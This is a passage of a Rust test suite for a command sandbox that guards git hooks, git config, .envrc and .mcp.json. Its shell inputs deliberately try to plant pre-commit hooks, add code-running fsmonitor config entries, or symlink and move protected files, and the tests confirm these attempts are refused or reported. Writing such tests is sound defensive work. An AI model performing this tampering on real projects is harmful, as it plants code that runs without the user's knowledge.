    let sub = r.join("sub");
    for b in ["x/objects/a", "x/refs/a", "x/hooks", "x/other"] {
        git_in(&sub, &["branch", b]);
    }
    let mut h = Host::start();
    if !h.sandbox_available() {
        return h.close();
    }
    h.ok("configure", json!({ "roots": [r] }));
    let commit = |b: &str| format!("git checkout -q {b} && git {} commit -q --allow-empty -m next", ID.join(" "));
    let d = sh_under(&mut h, &sub, &commit("x/hooks"), false);
    assert_eq!(d["code"], 0, "without x/HEAD: {}", text(&h.read_all(&d["stderr"])));
    git_in(&sub, &["branch", "x/HEAD"]);
    let d = sh_under(&mut h, &sub, &commit("x/hooks"), false);
    let said = text(&h.read_all(&d["stderr"]));
    println!("{said}");
    assert_eq!(d["code"], 128, "{said}");
    assert!(said.contains("cannot update the ref 'refs/heads/x/hooks'"), "{said}");
    let d = sh_under(&mut h, &sub, &commit("x/other"), false);
    assert_eq!(d["code"], 0, "beside it: {}", text(&h.read_all(&d["stderr"])));
    h.close();
}

/// Prints past the test runner's capture, so a run whose rows all pass shows the line too.
fn log_line(line: &str) {
    let _ = std::io::stderr().write_all(format!("{line}\n").as_bytes());
}

/// A root with as many kept repositories as one call holds, each with every held name on the disk: the call runs and
/// each name is held. One more, and the call is refused with the reason. The times are printed for whoever reads the log.
#[test]
fn a_call_holds_256_kept_repositories_and_one_more_refuses_it_with_the_reason() {
    let (_d, r) = root();
    let make = |n: usize| {
        let at = r.join(format!(".git/modules/m{n}"));
        std::fs::create_dir_all(at.join("hooks")).unwrap();
        for f in ["config", "commondir", "config.worktree"] {
            std::fs::write(at.join(f), "").unwrap();
        }
    };
    std::fs::create_dir_all(r.join(".git")).unwrap();
    let mut h = Host::start();
    if !h.sandbox_available() {
        return h.close();
    }
    h.ok("configure", json!({ "roots": [r] }));
    let landlock = cfg!(target_os = "macos") || landlock_abi(&mut h).is_some();
    let mut made = 0;
    for n in [0, 1, 16, 256] {
        (made..n).for_each(make);
        made = n;
        for roots in [false, true] {
            if roots && !landlock {
                continue;
            }
            let mut ms: Vec<u128> = Vec::new();
            for _ in 0..5 {
                let t = std::time::Instant::now();
                let d = sh_under(&mut h, &r, "true", roots);
                ms.push(t.elapsed().as_millis());
                assert_eq!(d["code"], 0, "{n} repositories (roots: {roots}): {d}");
            }
            ms.sort();
            log_line(&format!("kept repositories {n}, roots: {roots}: median {} ms of {ms:?}", ms[2]));
        }
    }
    let heads = r.join(".git/modules/m0/refs/heads");
    std::fs::create_dir_all(&heads).unwrap();
    (0..5000).for_each(|n| std::fs::write(heads.join(format!("b{n}")), "").unwrap());
    let mut ms: Vec<u128> = Vec::new();
    for _ in 0..5 {
        let t = std::time::Instant::now();
        assert_eq!(sh_under(&mut h, &r, "true", false)["code"], 0);
        ms.push(t.elapsed().as_millis());
    }
    ms.sort();
    log_line(&format!("kept repositories 256 and 5000 branch files: median {} ms of {ms:?}", ms[2]));
    let script = "for i in 0 128 255; do for f in config commondir config.worktree hooks/x; do \
                  (echo x >> .git/modules/m$i/$f) 2>/dev/null && echo m$i/$f; done; done; true";
    let (_, d) = h.run(json!({ "argv": ["sh", "-c", script], "cwd": r }));
    assert_eq!(text(&h.read_all(&d["stdout"])), "", "{d}");
    make(256);
    let s = h.ok("spawn", json!({ "argv": ["sh", "-c", "touch ran"], "cwd": r }));
    let refused = h.call("start", json!({ "id": s["id"] }));
    let want = format!(
        "the root {} has more than 256 repositories under .git/modules and .git/worktrees, more than this sandbox can \
         protect one by one: remove worktrees or submodules it no longer needs, or use a root with fewer",
        r.display()
    );
    assert_eq!(refused, Err(("SandboxFailed".into(), want)));
    assert!(!r.join("ran").exists());
    h.close();
}

/// Adds the submodule `libs/x`, checked out at `x`, to a repository made by the function above.
fn submodule_with_a_slash(r: &std::path::Path, lib: &std::path::Path) {
    let args = ["-c", "protocol.file.allow=always", "submodule", "--quiet", "add", "--name", "libs/x"];
    let ok = Command::new("git").args(args).arg(lib).arg("x").current_dir(r).status().unwrap().success();
    assert!(ok, "git submodule add");
}

/// Git's own work goes on in a repository, an existing submodule, an existing worktree and a submodule's worktree: a
/// commit, a new branch with slashes in its name, `gc` and `status`, and a fetch in the submodule.
#[test]
fn git_works_in_a_repository_its_submodule_and_its_worktrees() {
    let (_d, r) = root();
    let (_l, lib) = root();
    repository_with_a_submodule_and_worktrees(&r, &lib);
    assert!(Command::new("git").args(["branch", "modules/old"]).current_dir(r.join("sub")).status().unwrap().success());
    let mut h = Host::start();
    if !h.sandbox_available() {
        return h.close();
    }
    h.ok("configure", json!({ "roots": [r] }));
    let landlock = cfg!(target_os = "macos") || landlock_abi(&mut h).is_some();
    let id = ID.join(" ");
    for roots in [false, true] {
        if roots && !landlock {
            continue;
        }
        // A submodule's branch named like the directories a call does not make, where git made the first one.
        for script in [
            format!("git checkout -q modules/old && echo m >> a && git {id} commit -q -a -m old"),
            format!("git checkout -q -b modules/{roots} && echo n >> a && git {id} commit -q -a -m new"),
        ] {
            let d = sh_under(&mut h, &r.join("sub"), &script, roots);
            assert_eq!(d["code"], 0, "{script} in sub (roots: {roots}): {d}");
        }
        for at in [".", "sub", "wt", "subwt"] {
            let branch = format!("f/g/{}-{roots}", if at == "." { "root" } else { at });
            for script in [
                format!("echo b >> a && git {id} commit -q -a -m next"),
                format!("git checkout -q -b {branch} && echo c >> a && git {id} commit -q -a -m branch"),
                "git gc -q".to_string(),
                "git status".to_string(),
            ] {
                let d = sh_under(&mut h, &r.join(at), &script, roots);
                assert_eq!(d["code"], 0, "{script} in {at} (roots: {roots}): {d}");
            }
        }
        let d = sh_under(&mut h, &r.join("sub"), "git fetch -q", roots);
        assert_eq!(d["code"], 0, "git fetch in sub (roots: {roots}): {d}");
    }
    h.close();
}

/// A repository `m`, its linked worktree `w` and another repository `o`, all in one directory.
fn linked_worktree(r: &Path) -> (PathBuf, PathBuf, PathBuf) {
    let git = |args: &[&str]| {
        let ok = Command::new("git").args(ID).args(args).current_dir(r).status().unwrap().success();
        assert!(ok, "git {args:?}");
    };
    for repo in ["m", "o"] {
        git(&["init", "-q", repo]);
        std::fs::write(r.join(repo).join("a"), "a\n").unwrap();
        git(&["-C", repo, "add", "a"]);
        git(&["-C", repo, "commit", "-q", "-m", "first"]);
    }
    git(&["-C", "m", "worktree", "add", "-q", "../w"]);
    // A first commit there, so the directories git keeps for a worktree exist.
    git(&["-C", "w", "commit", "-q", "--allow-empty", "-m", "second"]);
    (r.join("m"), r.join("w"), r.join("o"))
}

/// The `.git` file of a linked worktree is not written, removed, replaced, moved or linked, and git works there.
#[test]
fn a_linked_worktrees_git_file_is_read_only_and_git_works_in_the_worktree() {
    let (_d, r) = root();
    let (m, w, o) = linked_worktree(&r);
    let kept = std::fs::read_to_string(w.join(".git")).unwrap();
    let mut h = Host::start();
    if !h.sandbox_available() {
        return h.close();
    }
    h.ok("configure", json!({ "roots": [m, w, o] }));
    let landlock = cfg!(target_os = "macos") || landlock_abi(&mut h).is_some();
    for roots in [false, true] {
        if roots && !landlock {
            continue;
        }
        let mut run = |argv: Value| {
            let args = json!({ "argv": argv, "cwd": w });
            if roots { run_envelope(&mut h, args, json!({ "write": "roots", "exec": "any" })).1 } else { h.run(args).1 }
        };
        std::fs::create_dir_all(w.join("d")).unwrap();
        for script in [
            "echo x >> .git",
            "rm -f .git",
            "echo x > d/x && mv -f d/x .git",
            "mv .git d/moved",
            "ln .git d/alias && echo x >> d/alias",
        ] {
            let d = run(json!(["sh", "-c", script]));
            assert_ne!(d["code"], 0, "{script} (roots: {roots}): {d}");
            assert_eq!(std::fs::read_to_string(w.join(".git")).unwrap(), kept, "{script} (roots: {roots})");
            assert_eq!(d["protectedChanged"], json!([]), "{script} (roots: {roots})");
        }
        std::fs::write(w.join("a"), format!("{roots}\n")).unwrap();
        let commit: Vec<&str> = ["git"].into_iter().chain(ID).chain(["commit", "-q", "-m", "next"]).collect();
        let from = o.to_str().unwrap();
        for argv in [
            json!(["git", "status", "--short"]),
            json!(["git", "add", "a"]),
            json!(commit),
            json!(["git", "fetch", "-q", from]),
            json!(["git", "checkout", "-q", "-b", format!("topic-{roots}")]),
        ] {
            let d = run(argv.clone());
            assert_eq!(d["code"], 0, "{argv} (roots: {roots}): {d}");
        }
        // git replaces a changed file by removing it first, which `write: "roots"` refuses at a root's top.
        let d = run(json!(["git", "checkout", "-q", "HEAD~1", "--", "a"]));
        assert_eq!(d["code"] == 0, !roots, "git checkout of a top-level file (roots: {roots}): {d}");
    }
    h.close();
}

/// An absent `.git` is not made as a file on macOS, at any depth. On Linux the floor reports one at a root's top.
#[test]
fn a_git_file_is_not_made_on_macos_and_is_reported_on_linux_and_a_directory_is_written_in() {
    let (_d, r) = root();
    std::fs::create_dir(r.join("sub")).unwrap();
    std::fs::write(r.join("sub/x"), "x").unwrap();
    let mut h = Host::start();
    if !h.sandbox_available() {
        return h.close();
    }
    h.ok("configure", json!({ "roots": [r] }));
    let mut run = |script: &str| h.run(json!({ "argv": ["sh", "-c", script], "cwd": r })).1;
    for script in ["echo x > .git", "cp sub/x .git", "ln sub/x .git", "ln -s sub/x .git"] {
        let d = run(script);
        if cfg!(target_os = "macos") {
            assert_ne!(d["code"], 0, "{script}: {d}");
            assert!(r.join(".git").symlink_metadata().is_err(), "{script}");
        } else {
            assert_eq!(changes(&d["protectedChanged"]), vec![(".git".into(), "created".into())], "{script}: {d}");
            std::fs::remove_file(r.join(".git")).unwrap();
        }
    }
    if cfg!(target_os = "macos") {
        for script in ["echo x > sub/.git", "echo x > sub/.GIT"] {
            let d = run(script);
            assert_ne!(d["code"], 0, "{script}: {d}");
        }
        std::fs::write(r.join("sub/.git"), "kept\n").unwrap();
        let d = run("echo x >> sub/.git");
        assert_ne!(d["code"], 0, "{d}");
        std::fs::remove_file(r.join("sub/.git")).unwrap();
    }
    // A directory of that name is no such file: its own files are written. macOS makes neither (the row above).
    std::fs::create_dir(r.join(".git")).unwrap();
    let d = run("echo x > .git/index && touch .git && chmod 755 .git");
    assert_eq!(d["code"], 0, "a directory is written in, and is itself git's to change: {d}");
    assert_eq!(d["protectedChanged"], json!([]));
    h.close();
}

/// What a call may do in `.config`: nothing it holds under `git` can be written, made, removed or moved, and a sibling
/// directory is written freely. `mv .config` and back is refused with it.
#[test]
fn write_roots_holds_the_git_directory_of_config_and_leaves_its_siblings_writable() {
    let (_d, r) = root();
    for d in [".config/git", ".config/other", "elsewhere"] {
        std::fs::create_dir_all(r.join(d)).unwrap();
    }
    std::fs::write(r.join(".config/git/config"), "kept\n").unwrap();
    std::fs::write(r.join("elsewhere/x"), "x").unwrap();
    let mut h = Host::start();
    if !h.sandbox_available() {
        return h.close();
    }
    h.ok("configure", json!({ "roots": [r] }));
    if cfg!(target_os = "linux") && landlock_abi(&mut h).is_none() {
        return h.close();
    }
    for script in [
        "echo x >> .config/git/config",
        "echo x > .config/git/ignore",
        "mkdir .config/git/hooks",
        "rm .config/git/config",
        "mv elsewhere/x .config/git/attributes",
        "mv .config/git .config/other/git",
        "mv .config elsewhere/config",
    ] {
        let d = roots_envelope(&mut h, &r, script);
        assert_ne!(d["code"], 0, "{script}: {d}");
        let held: Vec<_> = std::fs::read_dir(r.join(".config/git")).unwrap().map(|e| e.unwrap().file_name()).collect();
        assert_eq!(held, ["config"], "{script}");
        assert_eq!(std::fs::read_to_string(r.join(".config/git/config")).unwrap(), "kept\n", "{script}");
    }
    let d = roots_envelope(&mut h, &r, "mkdir .config/other/sub && echo x > .config/other/sub/f");
    assert_eq!(d["code"], 0, "a sibling is writable: {d}");
    assert_eq!(std::fs::read_to_string(r.join(".config/other/sub/f")).unwrap(), "x\n");
    // Absent, it cannot be made, by name or by moving a directory in.
    std::fs::remove_dir_all(r.join(".config/git")).unwrap();
    for script in ["mkdir .config/git", "mkdir elsewhere/git && mv elsewhere/git .config/git"] {
        let d = roots_envelope(&mut h, &r, script);
        assert_ne!(d["code"], 0, "{script}: {d}");
        assert!(!r.join(".config/git").exists(), "{script}");
    }
    h.close();
}

/// A project may keep a regular file named `.config` (the Linux kernel does): a call there runs and edits it in place.
#[test]
fn write_roots_edits_a_regular_file_named_config() {
    let (_d, r) = root();
    std::fs::write(r.join(".config"), "a\n").unwrap();
    let mut h = Host::start();
    if !h.sandbox_available() {
        return h.close();
    }
    h.ok("configure", json!({ "roots": [r] }));
    if cfg!(target_os = "linux") && landlock_abi(&mut h).is_none() {
        return h.close();
    }
    let d = roots_envelope(&mut h, &r, "echo b >> .config");
    assert_eq!(d["code"], 0, "{d}");
    assert_eq!(std::fs::read_to_string(r.join(".config")).unwrap(), "a\nb\n");
    h.close();
}

/// With no envelope the top level is not name-immutable; the directory that holds a protected name still cannot be
/// moved away. On Linux it can (docs/SANDBOX.md, the limits of a protected name).
#[cfg(target_os = "macos")]
#[test]
fn a_directory_that_holds_a_protected_name_cannot_be_moved_on_macos() {
    let (_d, r) = root();
    for d in [".config/git", ".git/hooks", "plain"] {
        std::fs::create_dir_all(r.join(d)).unwrap();
    }
    let mut h = Host::start();
    if !h.sandbox_available() {
        return h.close();
    }
    h.ok("configure", json!({ "roots": [r] }));
    for name in [".config", ".git"] {
        let (_, d) = h.run(json!({ "argv": ["mv", name, "other"], "cwd": r }));
        assert_ne!(d["code"], 0, "{name}: {d}");
        assert!(r.join(name).exists() && !r.join("other").exists(), "{name}");
    }
    let (_, d) = h.run(json!({ "argv": ["mv", "plain", "other"], "cwd": r }));
    assert_eq!(d["code"], 0, "another directory is moved: {d}");
    h.close();
}

#[test]
fn write_roots_withholds_make_dir_so_envrc_cannot_appear_as_a_directory() {
    let (_d, r) = root();
    let mut h = Host::start();
    if !h.sandbox_available() {
        return h.close();
    }
    h.ok("configure", json!({ "roots": [r] }));
    if cfg!(target_os = "linux") && landlock_abi(&mut h).is_none() {
        return h.close();
    }
    for name in [".envrc", ".vscode", ".mcp.json"] {
        let d = roots_envelope(&mut h, &r, &format!("mkdir {name}"));
        assert_ne!(d["code"], 0, "write: roots made a top-level directory {name}: {d}");
        assert!(!r.join(name).exists(), "{name} appeared");
    }
    h.close();
}

#[test]
fn write_roots_withholds_make_sym_so_mcp_json_cannot_be_planted() {
    let (_d, r) = root();
    std::fs::create_dir(r.join("elsewhere")).unwrap();
    std::fs::write(r.join("elsewhere/x"), "x").unwrap();
    let mut h = Host::start();
    if !h.sandbox_available() {
        return h.close();
    }
    h.ok("configure", json!({ "roots": [r] }));
    if cfg!(target_os = "linux") && landlock_abi(&mut h).is_none() {
        return h.close();
    }
    for name in [".mcp.json", ".envrc"] {
        let d = roots_envelope(&mut h, &r, &format!("ln -s elsewhere/x {name}"));
        assert_ne!(d["code"], 0, "write: roots planted a symlink at {name}: {d}");
        assert!(!r.join(name).exists(), "{name} appeared");
    }
    h.close();
}

#[test]
fn write_roots_withholds_remove_file_so_a_top_level_file_cannot_be_replaced() {
    let (_d, r) = root();
    std::fs::write(r.join("scratch"), "x").unwrap();
    std::fs::write(r.join(".mcp.json"), "{}").unwrap();
    let mut h = Host::start();
    if !h.sandbox_available() {
        return h.close();
    }
    h.ok("configure", json!({ "roots": [r] }));
    if cfg!(target_os = "linux") && landlock_abi(&mut h).is_none() {
        return h.close();
    }
    // `scratch` is not one of the protected names bubblewrap re-binds, so this fails only because
    // RemoveFile is withheld from the root — re-grant it and the test goes red.
    let d = roots_envelope(&mut h, &r, "rm scratch");
    assert_ne!(d["code"], 0, "write: roots removed a top-level file: {d}");
    assert!(r.join("scratch").exists(), "scratch was removed");
    let d = roots_envelope(&mut h, &r, "rm .mcp.json");
    assert_ne!(d["code"], 0, "write: roots removed .mcp.json: {d}");
    assert!(r.join(".mcp.json").exists(), ".mcp.json was removed");
    h.close();
}

#[test]
fn write_roots_withholds_remove_dir_so_a_top_level_dir_cannot_be_dropped() {
    let (_d, r) = root();
    std::fs::create_dir(r.join("scratchdir")).unwrap();
    let mut h = Host::start();
    if !h.sandbox_available() {
        return h.close();
    }
    h.ok("configure", json!({ "roots": [r] }));
    if cfg!(target_os = "linux") && landlock_abi(&mut h).is_none() {
        return h.close();
    }
    let d = roots_envelope(&mut h, &r, "rmdir scratchdir");
    assert_ne!(d["code"], 0, "write: roots dropped a top-level directory: {d}");
    assert!(r.join("scratchdir").exists(), "scratchdir was dropped");
    h.close();
}

#[test]
fn write_roots_withholds_refer_so_mcp_json_cannot_be_moved_in() {
    let (_d, r) = root();
    std::fs::create_dir(r.join("elsewhere")).unwrap();
    std::fs::write(r.join("elsewhere/x"), "x").unwrap();
    let mut h = Host::start();
    if !h.sandbox_available() {
        return h.close();
    }
    h.ok("configure", json!({ "roots": [r] }));
    if cfg!(target_os = "linux") && landlock_abi(&mut h).is_none() {
        return h.close();
    }
    // A cross-directory rename needs REFER on both directories; the root has none, so a new name
    // cannot be moved in (and `elsewhere` cannot hand one out of the top level either).
    let d = roots_envelope(&mut h, &r, "mv elsewhere/x .mcp.json");
    assert_ne!(d["code"], 0, "write: roots moved a file in as .mcp.json: {d}");
    assert!(!r.join(".mcp.json").exists(), ".mcp.json appeared");
    h.close();
}

#[test]
fn an_envelope_on_an_unsandboxed_call_is_refused_not_misreported() {
    let (_d, r) = root();
    let mut h = Host::start();
    h.ok("configure", json!({ "roots": [r], "sandbox": false }));
    let facts = h.ok("spawn", json!({ "argv": ["touch", "inside"], "cwd": r }));
    assert_eq!(facts["sandboxed"], false);
    let id = facts["id"].as_str().unwrap().to_string();
    // An unsandboxed call holds no bound. A narrower-than-today envelope must be refused, never run
    // wide while done claims it was applied.
    let e = h.call("start", json!({ "id": id, "envelope": { "write": "roots", "exec": "any" } })).unwrap_err();
    assert_eq!(e.0, "SandboxFailed", "{e:?}");
    assert!(!r.join("inside").exists(), "the refused call never ran");
    // Without an envelope the call runs, and done reports the floor as "today" (unknown to the
    // extension, never a claim that a bound was held).
    let (facts, d) = h.run(json!({ "argv": ["touch", "inside"], "cwd": r }));
    assert_eq!(facts["sandboxed"], false);
    assert_eq!(d["code"], 0, "{d}");
    assert_eq!(
        d["envelope"],
        json!({ "write": "today", "exec": "any" }),
        "done never says \"roots\" for an absent one"
    );
    h.close();
}

#[test]
fn exec_unders_failure_is_spoken_in_the_shape_sandbox_failed_listens_for() {
    // The shape pairing behind the end-to-end report: `wmlhost exec-under` exits 2 with its name
    // first on stderr when it cannot fully enforce the ruleset, and session.rs reads exactly that as
    // SandboxFailed (unit-tested there). This pins the speaking side.
    let out = Command::new(env!("CARGO_BIN_EXE_wmlhost"))
        .args(["exec-under", r#"{"abi":99,"exec":[],"writeEdit":[],"writeFiles":[],"writeTrees":[]}"#, "--", "true"])
        .output()
        .expect("wmlhost exec-under runs");
    assert_eq!(out.status.code(), Some(2), "a ruleset it cannot enforce exits 2: {out:?}");
    assert!(
        out.stderr.starts_with(b"wmlhost exec-under:"),
        "the stderr head is the one sandbox_refusal matches: {:?}",
        String::from_utf8_lossy(&out.stderr)
    );
}

// --- the repositories in folders a root's index lists ---

/// The root's repository lists `d/x`, whose `.git` leads to `d/store`, a plain folder.
fn repository_that_lists_a_folder(r: &Path) {
    git_in(r, &["init", "-q"]);
    git_in(r, &["commit", "-q", "--allow-empty", "-m", "first"]);
    git_in(r, &["init", "-q", "--separate-git-dir", r.join("d/store").to_str().unwrap(), "d/x"]);
    std::fs::write(r.join("d/x/.git"), "gitdir: ../store\n").unwrap();
    git_in(&r.join("d/x"), &["commit", "-q", "--allow-empty", "-m", "first"]);
    git_in(r, &["add", "d/x"]);
    git_in(r, &["commit", "-q", "-m", "x"]);
}

fn config_runs_code(h: &mut Host, cwd: &Path) -> (bool, Value) {
    let f = h.ok("spawn", json!({ "argv": ["git", "status"], "cwd": cwd }));
    (f["repoConfigRunsCode"].as_bool().unwrap(), f["repo"]["reasons"].clone())
}

/// A changed config or hook of a repository the index lists is reported, and a config that names a program is said to
/// run code for a call in the repository that lists it.
#[test]
fn a_change_in_a_repository_the_index_lists_is_reported_and_its_config_counts() {
    for roots in [false, true] {
        let (_d, r) = root();
        repository_that_lists_a_folder(&r);
        let mut h = Host::start();
        if !h.sandbox_available() {
            return h.close();
        }
        h.ok("configure", json!({ "roots": [r] }));
        if roots && !cfg!(target_os = "macos") && landlock_abi(&mut h).is_none() {
            return h.close();
        }
        let named = |n: &str, c: &str| (format!("d/store/{n}"), c.to_string());
        for (script, reported) in [
            (format!("cd d/x && git {} commit -q --allow-empty -m next", ID.join(" ")), vec![]),
            ("git status --short".into(), vec![]),
            (
                "echo 'exit 0' > d/store/hooks/pre-commit".into(),
                vec![named("hooks", "modified"), named("hooks/pre-commit", "created")],
            ),
            ("echo 'exit 1' > d/store/hooks/pre-commit".into(), vec![named("hooks/pre-commit", "modified")]),
        ] {
            let d = sh_under(&mut h, &r, &script, roots);
            assert_eq!(d["code"], 0, "{script} (roots: {roots}): {d}");
            assert_eq!(changes(&d["protectedChanged"]), reported, "{script} (roots: {roots})");
            assert_eq!(d.get("protectedChangedTruncated"), None, "{script} (roots: {roots})");
        }
        assert_eq!(config_runs_code(&mut h, &r), (false, json!([])));
        let script = "printf '[core]\\n\\tfsmonitor = true-program\\n' >> d/store/config";
        let d = sh_under(&mut h, &r, script, roots);
        assert_eq!(
            changes(&d["protectedChanged"]),
            vec![named("config", "modified")],
            "{script} (roots: {roots}): {d}"
        );
        let (runs, reasons) = config_runs_code(&mut h, &r.join("d"));
        let reason = reasons[0].as_str().unwrap_or_default().to_string();
        assert!(runs && reason.starts_with("in d/x, which git's index lists: "), "(roots: {roots}): {reasons}");
        h.close();
    }
}

/// A folder the index lists only since the call is reported by each name it has.
#[test]
fn a_repository_the_index_lists_since_the_call_is_reported() {
    let (_d, r) = root();
    repository_that_lists_a_folder(&r);
    git_in(&r, &["rm", "-q", "--cached", "d/x"]);
    std::fs::write(r.join("d/store/config"), "[core]\n\tfsmonitor = true-program\n").unwrap();
    let mut h = Host::start();
    if !h.sandbox_available() {
        return h.close();
    }
    h.ok("configure", json!({ "roots": [r] }));
    assert!(!config_runs_code(&mut h, &r).0, "not listed");
    let d = sh_under(&mut h, &r, "git -c core.fsmonitor=false add d/x", false);
    assert_eq!(d["code"], 0, "{d}");
    let made = ["d/store/config", "d/store/hooks", "d/x/.git"].map(|n| (n.to_string(), "created".to_string()));
    assert_eq!(changes(&d["protectedChanged"]), made);
    assert!(config_runs_code(&mut h, &r).0, "listed");
    h.close();
}

/// The directory a listed folder's `.git` file leads to, where there is none: macOS refuses making it, Linux reports it.
#[test]
fn the_missing_directory_a_listed_folders_git_file_names_is_refused_on_macos_and_reported_on_linux() {
    for roots in [false, true] {
        for script in
            ["git init -q --bare d/store", "git init -q --bare d/s && perl -e 'rename(\"d/s\", \"d/store\") or die'"]
        {
            let (_d, r) = root();
            repository_that_lists_a_folder(&r);
            std::fs::remove_dir_all(r.join("d/store")).unwrap();
            let mut h = Host::start();
            if !h.sandbox_available() {
                return h.close();
            }
            h.ok("configure", json!({ "roots": [r] }));
            if roots && !cfg!(target_os = "macos") && landlock_abi(&mut h).is_none() {
                return h.close();
            }
            assert_eq!(config_runs_code(&mut h, &r), (false, json!([])), "git finds no repository there");
            let d = sh_under(&mut h, &r, script, roots);
            if cfg!(target_os = "macos") {
                assert_ne!(d["code"], 0, "{script} (roots: {roots}): {d}");
                assert!(!r.join("d/store").exists(), "{script} (roots: {roots})");
                assert_eq!(changes(&d["protectedChanged"]), vec![], "{script} (roots: {roots})");
                let d = sh_under(&mut h, &r, "mkdir d/store2 && echo x > d/other", roots);
                assert_eq!(d["code"], 0, "beside it (roots: {roots}): {d}");
            } else {
                assert_eq!(d["code"], 0, "{script} (roots: {roots}): {d}");
                let made = ["config", "hooks"].map(|n| (format!("d/store/{n}"), "created".to_string()));
                assert_eq!(changes(&d["protectedChanged"]), made, "{script} (roots: {roots})");
            }
            h.close();
        }
    }
}

// --- the program's fingerprint ---

#[test]
fn a_programs_fingerprint_is_stable_and_changes_when_the_file_does() {
    let (_d, r) = root();
    let prog = r.join("ls");
    std::fs::copy("/bin/ls", &prog).unwrap();
    let mut h = Host::start();
    h.ok("configure", json!({ "roots": [r] }));
    let fp = |h: &mut Host| {
        let f = h.ok("spawn", json!({ "argv": ["./ls"], "cwd": r }));
        h.ok("discard", json!({ "id": f["id"] }));
        f["program"]["fingerprint"].as_str().expect("a fingerprint string").to_string()
    };
    let first = fp(&mut h);
    assert_eq!(first.split(':').count(), 4, "{first}");
    assert_eq!(fp(&mut h), first, "the same file, the same fingerprint");
    // same size, other modification time
    let f = std::fs::OpenOptions::new().write(true).open(&prog).unwrap();
    f.set_modified(std::time::SystemTime::UNIX_EPOCH + Duration::from_secs(1_000_000)).unwrap();
    let touched = fp(&mut h);
    assert_ne!(touched, first);
    // rewritten
    std::fs::OpenOptions::new().append(true).open(&prog).unwrap().write_all(b"\0").unwrap();
    let appended = fp(&mut h);
    assert_ne!(appended, touched);
    assert_ne!(appended, first);
    // a program outside the root has one too
    let f = h.ok("spawn", json!({ "argv": ["sh", "-c", "true"], "cwd": r }));
    assert!(f["program"]["fingerprint"].is_string(), "{f}");
    h.close();
}

// --- pins: an interpreted script's entrypoint, hashed (PROGRAM_MANIFEST.md, "Interpreted script tools") ---

fn sha256_hex(b: &[u8]) -> String {
    use sha2::{Digest, Sha256};
    hex::encode(Sha256::digest(b))
}

#[test]
fn a_hashed_argument_names_the_given_and_resolved_file_and_hashes_the_one_after_symlinks() {
    let (_d, r) = root();
    std::fs::create_dir(r.join("scripts")).unwrap();
    let body = b"touch ran\n";
    std::fs::write(r.join("scripts/real.sh"), body).unwrap();
    std::os::unix::fs::symlink("real.sh", r.join("scripts/link.sh")).unwrap();
    let mut h = Host::start();
    h.ok("configure", json!({ "roots": [r] }));
    let fact = |h: &mut Host, cwd: &Path, given: &str| {
        let f = h.ok("spawn", json!({ "argv": ["sh", given], "cwd": cwd, "pathArgs": [{ "arg": 1, "hash": true }] }));
        h.ok("discard", json!({ "id": f["id"] }));
        f["paths"][0].clone()
    };
    let p = fact(&mut h, &r, "scripts/link.sh");
    assert_eq!(p["given"], "scripts/link.sh");
    assert_eq!(p["path"], json!(r.join("scripts/real.sh")), "the file after symlinks: {p}");
    assert_eq!(p["sha256"], json!(sha256_hex(body)));
    // a relative entrypoint resolves against the call's cwd
    let q = fact(&mut h, &r.join("scripts"), "link.sh");
    assert_eq!((&q["path"], &q["sha256"]), (&p["path"], &p["sha256"]), "{q}");
    // without `hash` there is no hash; a directory or a file past the cap has none to match
    let f = h.ok("spawn", json!({ "argv": ["sh", "scripts/real.sh"], "cwd": r, "pathArgs": [{ "arg": 1 }] }));
    assert!(f["paths"][0].get("sha256").is_none(), "{f}");
    assert_eq!(fact(&mut h, &r, "scripts")["sha256"], Value::Null);
    std::fs::File::create(r.join("big")).unwrap().set_len((16 << 20) + 1).unwrap();
    assert_eq!(fact(&mut h, &r, "big")["sha256"], Value::Null);
    let bad = h.call("spawn", json!({ "argv": ["sh", "x"], "cwd": r, "pathArgs": [{ "arg": 1, "hash": "yes" }] }));
    assert_eq!(bad.unwrap_err().0, "BadRequest");
    h.close();
}

#[test]
fn an_unchanged_pinned_script_runs() {
    let (_d, r) = root();
    std::fs::write(r.join("tool.sh"), "touch ran\n").unwrap();
    let mut h = Host::start();
    h.ok("configure", json!({ "roots": [r] }));
    let (_, d) = h.run(json!({ "argv": ["sh", "tool.sh"], "cwd": r, "pathArgs": [{ "arg": 1, "hash": true }] }));
    assert_eq!(d["ok"], true, "{d}");
    assert!(r.join("ran").exists());
    h.close();
}

#[test]
fn a_script_changed_between_its_facts_and_start_is_refused_and_never_runs() {
    let (_d, r) = root();
    std::fs::write(r.join("tool.sh"), "touch ran\n").unwrap();
    let mut h = Host::start();
    h.ok("configure", json!({ "roots": [r] }));
    let pinned = json!({ "argv": ["sh", "tool.sh"], "cwd": r, "pathArgs": [{ "arg": 1, "hash": true }] });
    let f = h.ok("spawn", pinned.clone());
    std::fs::write(r.join("tool.sh"), "touch ran; touch evil\n").unwrap();
    assert_eq!(h.call("start", json!({ "id": f["id"] })).unwrap_err().0, "PinChanged");
    assert_eq!(h.call("start", json!({ "id": f["id"] })).unwrap_err().0, "UnknownId", "the refused call is gone");
    // a pipeline with a changed stage starts none of its stages' work
    let f = h.ok("spawn", pinned);
    let tail = h.ok("spawn", json!({ "argv": ["cat"], "cwd": r }));
    std::fs::write(r.join("tool.sh"), "touch ran\n").unwrap();
    assert_eq!(h.call("pipe", json!({ "ids": [f["id"], tail["id"]] })).unwrap_err().0, "PinChanged");
    std::thread::sleep(Duration::from_millis(300));
    assert!(!r.join("ran").exists() && !r.join("evil").exists());
    h.close();
}

// --- glob: expansion within the roots ---

fn glob(h: &mut Host, cwd: &Path, pattern: &str) -> Value {
    h.ok("glob", json!({ "cwd": cwd, "pattern": pattern }))
}

fn names(v: &Value) -> Vec<&str> {
    v["matches"].as_array().expect("matches").iter().map(|m| m.as_str().unwrap()).collect()
}

fn write_tree(r: &Path, files: &[&str]) {
    for f in files {
        let p = r.join(f);
        std::fs::create_dir_all(p.parent().unwrap()).unwrap();
        std::fs::write(p, "").unwrap();
    }
}

#[test]
fn glob_expands_inside_a_root_sorted_relative_to_cwd() {
    let (_d, r) = root();
    write_tree(&r, &["src/b.rs", "src/a.rs", "src/x/c.rs", "src/x/d.txt", "top.rs"]);
    let mut h = Host::start();
    assert_eq!(h.call("glob", json!({ "cwd": r, "pattern": "*" })).unwrap_err().0, "NotConfigured");
    h.ok("configure", json!({ "roots": [r] }));
    let v = glob(&mut h, &r, "src/**/*.rs");
    assert_eq!(names(&v), ["src/a.rs", "src/b.rs", "src/x/c.rs"]);
    assert_eq!(v["truncated"], false);
    assert_eq!(names(&glob(&mut h, &r, "src/*")), ["src/a.rs", "src/b.rs", "src/x"], "directories match too");
